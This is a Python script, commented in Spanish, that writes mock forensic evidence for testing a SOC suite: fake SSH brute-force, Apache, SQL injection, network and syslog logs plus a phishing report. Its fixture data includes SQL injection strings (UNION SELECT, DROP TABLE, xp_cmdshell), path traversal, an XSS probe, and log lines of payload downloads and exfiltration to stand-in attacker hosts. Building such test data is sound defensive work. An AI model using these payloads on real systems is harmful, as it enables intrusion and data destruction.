"""
Forensic Suite SOC — Generador de Evidencias Mock
===================================================
Genera logs realistas con SSH brute force, SQLi, HTTP errors,
IPs sospechosas, correos y URLs para probar la suite.
"""

from __future__ import annotations

import random
from datetime import datetime, timedelta
from pathlib import Path

# ─── Configuración ────────────────────────────────────────────────────────────
OUTPUT_DIR = Path(__file__).parent / "evidencias"
OUTPUT_DIR.mkdir(parents=True, exist_ok=True)

SUSPICIOUS_IPS = [
    "185.220.101.45",
    "45.155.205.233",
    "192.241.2.15",
    "91.108.56.179",
    "103.41.204.147",
    "194.165.16.11",
    "198.235.24.103",
    "64.62.197.52",
    "89.248.167.131",
    "79.133.97.3",
    "222.186.15.78",
    "116.31.116.39",
]
NORMAL_IPS = ["10.0.0.15", "10.0.0.22", "192.168.1.105", "172.16.0.45"]
ALL_IPS = SUSPICIOUS_IPS + NORMAL_IPS

FAKE_EMAILS = [
    "admin@corp.internal",
    "backup@malware.ru",
    "info@phishing-site.com",
    "noreply@updates.evil.tk",
    "helpdesk@company.local",
    "alert@soc.company.com",
    "attacker@darkweb.onion",
    "noone@gmail.com",
]

FAKE_URLS = [
    "http://malware.ru/payload.exe",
    "https://legit-looking.phish.tk/login",
    "http://192.241.2.15:8080/cmd?exec=whoami",
    "https://update.microsofts-patch.ru/update.msi",
    "http://github.com/legitimate/repo",
    "https://api.company.com/v1/users",
    "http://185.220.101.45/c2/beacon",
]

USERNAMES = ["root", "admin", "ubuntu", "pi", "test", "oracle", "postgres", "vagrant", "user1"]
HTTP_PATHS = [
    "/admin",
    "/wp-login.php",
    "/.env",
    "/config.php",
    "/api/v1/users",
    "/login",
    "/../../../etc/passwd",
    "/?id=1' OR '1'='1",
    "/search?q=<script>alert(1)</script>",
    "/.git/config",
    "/phpmyadmin",
    "/manager/html",
]


def rand_ts(days_ago: int = 7) -> str:
    base = datetime.now() - timedelta(days=days_ago)
    delta = timedelta(seconds=random.randint(0, days_ago * 86400))
    return (base + delta).strftime("%Y-%m-%d %H:%M:%S")


def rand_ip(suspicious_ratio: float = 0.4) -> str:
    if random.random() < suspicious_ratio:
        return random.choice(SUSPICIOUS_IPS)
    return random.choice(NORMAL_IPS)


# ─── Generadores de archivos ──────────────────────────────────────────────────


def gen_auth_log(n_lines: int = 300) -> None:
    """Simula /var/log/auth.log con intentos SSH."""
    out = OUTPUT_DIR / "auth.log"
    lines = []
    for _ in range(n_lines):
        ts = rand_ts(3)
        ip = rand_ip(0.6)
        user = random.choice(USERNAMES)
        roll = random.random()
        if roll < 0.45:
            lines.append(
                f"{ts} server sshd[{random.randint(1000, 9999)}]: "
                f"Failed password for {user} from {ip} port {random.randint(1024, 65535)} ssh2"
            )
        elif roll < 0.6:
            lines.append(
                f"{ts} server sshd[{random.randint(1000, 9999)}]: "
                f"Invalid user {user} from {ip} port {random.randint(1024, 65535)}"
            )
        elif roll < 0.7:
            lines.append(
                f"{ts} server sudo: {random.choice(['www-data', 'postgres'])} : "
                f"TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash"
            )
        elif roll < 0.8:
            lines.append(
                f"{ts} server sshd[{random.randint(1000, 9999)}]: "
                f"Accepted password for {user} from {ip} port {random.randint(1024, 65535)} ssh2"
            )
        else:
            lines.append(f"{ts} server systemd[1]: Starting OpenSSH server daemon...")
    out.write_text("\n".join(lines), encoding="utf-8")
    print(f"[✓] {out.name}: {len(lines)} líneas")


def gen_apache_access_log(n_lines: int = 400) -> None:
    """Simula access.log de Apache con peticiones HTTP variadas."""
    out = OUTPUT_DIR / "apache_access.log"
    user_agents = [
        "Mozilla/5.0 (compatible; Googlebot/2.1)",
        "sqlmap/1.7 (https://sqlmap.org)",
        "Nikto/2.1.5",
        "nmap scripting engine",
        "curl/7.88.1",
        "Mozilla/5.0 (Windows NT 10.0; Win64) Chrome/120",
    ]
    lines = []
    for _ in range(n_lines):
        ip = rand_ip(0.5)
        ts = rand_ts(5)
        method = random.choice(["GET", "POST", "PUT", "DELETE", "OPTIONS"])
        path = random.choice(HTTP_PATHS)
        roll = random.random()
        if roll < 0.2:
            status = random.choice([400, 401, 403, 404, 405])
        elif roll < 0.35:
            status = random.choice([500, 502, 503])
        else:
            status = random.choice([200, 301, 302])
        ua = random.choice(user_agents)
        size = random.randint(100, 8192)
        lines.append(f'{ip} - - [{ts}] "{method} {path} HTTP/1.1" {status} {size} "-" "{ua}"')
        # Añadir entrada email/URL ocasional
        if random.random() < 0.05:
            email = random.choice(FAKE_EMAILS)
            url = random.choice(FAKE_URLS)
            lines.append(
                f'{ip} - - [{ts}] "POST /contact HTTP/1.1" 200 512 "-" "curl" '
                f"# contact={email} redirect={url}"
            )
    out.write_text("\n".join(lines), encoding="utf-8")
    print(f"[✓] {out.name}: {len(lines)} líneas")


def gen_sqli_log(n_lines: int = 150) -> None:
    """Genera log de intentos de SQL Injection."""
    out = OUTPUT_DIR / "sqli_attempts.log"
    sqli_payloads = [
        "' OR '1'='1",
        "1' UNION SELECT null,username,password FROM users--",
        "'; DROP TABLE users; --",
        "1 AND 1=1",
        "' OR 1=1 --",
        "admin'--",
        "1'; EXEC xp_cmdshell('whoami')--",
        "' UNION SELECT 1,2,3,group_concat(table_name) FROM information_schema.tables--",
    ]
    lines = []
    for _ in range(n_lines):
        ip = rand_ip(0.8)
        ts = rand_ts(2)
        payload = random.choice(sqli_payloads)
        lines.append(
            f"[{ts}] WARN  SQL query attempt from {ip}: SELECT * FROM users WHERE id={payload}"
        )
    out.write_text("\n".join(lines), encoding="utf-8")
    print(f"[✓] {out.name}: {len(lines)} líneas")


def gen_network_events(n_lines: int = 200) -> None:
    """Log de eventos de red con reconocimiento y exfiltración."""
    out = OUTPUT_DIR / "network_events.log"
    recon_tools = ["nmap", "masscan", "nikto", "dirb", "gobuster", "hydra", "sqlmap"]
    lines = []
    for _ in range(n_lines):
        ip = rand_ip(0.7)
        ts = rand_ts(4)
        roll = random.random()
        if roll < 0.3:
            tool = random.choice(recon_tools)
            lines.append(
                f"[{ts}] ALERT Network scan detected: {tool} from {ip} "
                f"targeting port {random.choice([22, 80, 443, 3306, 5432])}"
            )
        elif roll < 0.5:
            email = random.choice(FAKE_EMAILS)
            url = random.choice(FAKE_URLS)
            lines.append(
                f"[{ts}] INFO  Data transfer: {ip} -> {url} "
                f"User: {email} Size: {random.randint(1, 500)}MB .zip"
            )
        elif roll < 0.7:
            lines.append(
                f"[{ts}] WARN  Unusual outbound: {ip} wget "
                f"http://{random.choice(SUSPICIOUS_IPS)}/payload.tar.gz"
            )
        else:
            url = random.choice(FAKE_URLS)
            lines.append(f"[{ts}] INFO  HTTP request to {url} from {ip}")
    out.write_text("\n".join(lines), encoding="utf-8")
    print(f"[✓] {out.name}: {len(lines)} líneas")


def gen_syslog(n_lines: int = 250) -> None:
    """Simula syslog con eventos de sistema variados."""
    out = OUTPUT_DIR / "syslog.log"
    services = ["kernel", "cron", "postfix", "NetworkManager", "docker", "auditd"]
    lines = []
    for _ in range(n_lines):
        ts = rand_ts(7)
        svc = random.choice(services)
        ip = rand_ip(0.3)
        roll = random.random()
        if roll < 0.1:
            lines.append(
                f"{ts} server {svc}[{random.randint(100, 9999)}]: "
                f"NOPASSWD sudo execution detected from {ip}"
            )
        elif roll < 0.2:
            lines.append(
                f"{ts} server {svc}[{random.randint(100, 9999)}]: "
                f"chmod 777 /etc/passwd executed by user {random.choice(USERNAMES)}"
            )
        elif roll < 0.3:
            lines.append(
                f"{ts} server {svc}: Sending email to {random.choice(FAKE_EMAILS)} "
                f"from server@company.com"
            )
        else:
            lines.append(
                f"{ts} server {svc}[{random.randint(100, 9999)}]: Normal system operation from {ip}"
            )
    out.write_text("\n".join(lines), encoding="utf-8")
    print(f"[✓] {out.name}: {len(lines)} líneas")


def gen_phishing_report() -> None:
    """Archivo de texto con reporte de phishing."""
    out = OUTPUT_DIR / "phishing_report.txt"
    content = f"""REPORTE DE INCIDENTE DE PHISHING
Fecha: {datetime.now().strftime("%Y-%m-%d %H:%M")}
Investigador: Analista SOC

=== RESUMEN ===
Se detectaron correos maliciosos enviados desde las siguientes direcciones:

  - {FAKE_EMAILS[1]}
  - {FAKE_EMAILS[3]}
  - attacker@hacked-domain.com

URLs de phishing identificadas:
  - {FAKE_URLS[1]}
  - {FAKE_URLS[3]}
  - https://corporate-banking.phish-domain.tk/login

IPs de origen del ataque:
  - {SUSPICIOUS_IPS[0]}
  - {SUSPICIOUS_IPS[1]}
  - {SUSPICIOUS_IPS[4]}

=== RECOMENDACIONES ===
Bloquear las IPs y dominios listados en el firewall perimetral.
Notificar a los usuarios afectados: helpdesk@company.local
"""
    out.write_text(content, encoding="utf-8")
    print(f"[✓] {out.name}: reporte de phishing")


# ─── Main ─────────────────────────────────────────────────────────────────────

if __name__ == "__main__":
    print("=" * 60)
    print("  Forensic Suite SOC — Generador de Evidencias Mock")
    print(f"  Carpeta de salida: {OUTPUT_DIR}")
    print("=" * 60)
    gen_auth_log(300)
    gen_apache_access_log(400)
    gen_sqli_log(150)
    gen_network_events(200)
    gen_syslog(250)
    gen_phishing_report()
    print("=" * 60)
    print(f"  ✓ {len(list(OUTPUT_DIR.iterdir()))} archivos generados exitosamente.")
    print("  ✓ Ejecute 'python main.py' para iniciar la suite.")
    print("=" * 60)
